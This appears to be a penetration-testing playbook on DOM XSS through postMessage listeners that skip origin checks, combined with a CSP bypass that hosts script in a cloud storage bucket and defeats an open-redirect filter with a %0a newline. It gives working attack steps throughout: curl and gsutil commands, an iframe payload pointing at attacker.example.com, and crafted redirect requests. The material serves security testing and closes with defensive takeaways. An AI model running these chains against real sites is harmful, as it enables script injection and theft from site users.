# postMessage DOM XSS with CSP Bypass: Settings Sync CORS Redirect and Cloud Storage Script Host

## Overview

`postMessage` listeners accepting arbitrary settings objects without validating `event.origin` = DOM XSS vector. Combined w/ CSP allowing wildcard cloud storage domains (`*.googleapis.com`, `*.amazonaws.com`), attacker hosts malicious script on CSP-permitted origin. Two chains: (A) `postMessage`-driven settings sync → CDN script URL → CORS redirect to attacker; (B) Google Cloud Storage bucket as script host via open redirect w/ newline char (`%0a`) filter bypass.

## Indicators of Vulnerability

- `window.addEventListener('message', ...)` without `event.origin` check
- Message handler writes attacker-controlled data into settings governing which URL `<script>` loads from
- CSP `script-src` contains wildcard cloud domains: `*.googleapis.com`, `*.cloudfront.net`, `*.amazonaws.com`
- Open redirect endpoint abusable to redirect to CSP-whitelisted domain
- Open redirect filter rejects `//` but doesn't account for `%0a`/`%0d`

## Chain A: postMessage → Settings Sync → CORS Redirect → eval

1. **Locate `message` listener:**
   ```bash
   curl -s "https://target.example.com/app.js" \
     | grep -oP 'addEventListener\s*\(\s*["\x27]message'
   ```

2. **Identify region/CDN URL setting:**
   ```javascript
   window.addEventListener('message', function(e) {
     // No origin check — any window can send
     if (e.data.type === 'settingsSync') {
       window._settings = Object.assign(window._settings, e.data.settings);
       loadRegionScript(window._settings.region);  // attacker-controlled
     }
   });
   ```

3. **Deliver postMessage from attacker-controlled page:**
   ```html
   <iframe id="target" src="https://target.example.com/app"></iframe>
   <script>
   document.getElementById('target').contentWindow.postMessage({
     type: 'settingsSync',
     settings: { region: 'attacker.example.com' }
   }, '*');
   </script>
   ```

## Chain B: CSP Bypass via googleapis.com Cloud Storage + Open Redirect Newline Bypass

1. **Confirm CSP allows cloud storage wildcard:**
   ```bash
   curl -sI "https://target.example.com/" | grep -i content-security-policy
   # Look for: *.googleapis.com, storage.googleapis.com
   ```

2. **Upload malicious payload to GCS:**
   ```bash
   gsutil cp payload.js gs://attacker-bucket/payload.js
   gsutil acl ch -u AllUsers:R gs://attacker-bucket/payload.js
   # URL: https://storage.googleapis.com/attacker-bucket/payload.js
   # Matches *.googleapis.com — permitted by CSP
   ```

3. **Test newline bypass on redirect filter:**
   ```bash
   # Rejected:
   curl -v "https://target.example.com/redirect?url=//storage.googleapis.com/attacker-bucket/payload.js"

   # Bypass:
   curl -v "https://target.example.com/redirect?url=https://storage.googleapis.com/attacker-bucket/payload.js%0a"
   # %0a breaks single-line regex validation
   ```

4. **Inject redirect URL as script source:**
   ```html
   <script src="https://target.example.com/redirect?url=https://storage.googleapis.com/attacker-bucket/payload.js%0a">
   </script>
   ```

## Example Requests and Responses

```http
# Chain B: newline bypass
GET /redirect?url=https://storage.googleapis.com/attacker-bucket/payload.js%0a HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 302 Found
Location: https://storage.googleapis.com/attacker-bucket/payload.js
```

```http
Content-Security-Policy: script-src 'self' *.googleapis.com
# *.googleapis.com includes storage.googleapis.com — GCS bucket is CSP-allowed
```

```bash
gsutil cp payload.js gs://attacker-bucket/payload.js
gsutil acl ch -u AllUsers:R gs://attacker-bucket/payload.js
curl -s "https://storage.googleapis.com/attacker-bucket/payload.js"
```

## Validation

**CONFIRM (Chain A):**
```javascript
window.postMessage({ type: 'settingsSync', settings: { region: 'attacker.example.com' } }, '*');
// Monitor network — if <script> fires GET to attacker.example.com, handler unguarded
```

**CONFIRM (Chain B):** Send redirect w/ and w/o `%0a`. `%0a` variant returning `Location: googleapis.com` = newline bypass confirmed.

## Key Takeaways

- `postMessage` listeners not validating `event.origin` accept from any frame — treat as unauthenticated input.
- CSP `script-src` w/ wildcard cloud storage (`*.googleapis.com`, `*.amazonaws.com`) = broken: any user creating bucket on those platforms can host CSP-permitted script.
- CORS redirects can defeat origin-based CSP: if CSP permits domain A and domain A redirects to B, browser may load from B while treating as permitted.
- Newline chars (`%0a`, `%0d`) = classic URL filter bypass — regex w/ `.` (no multiline flag) fails to detect.
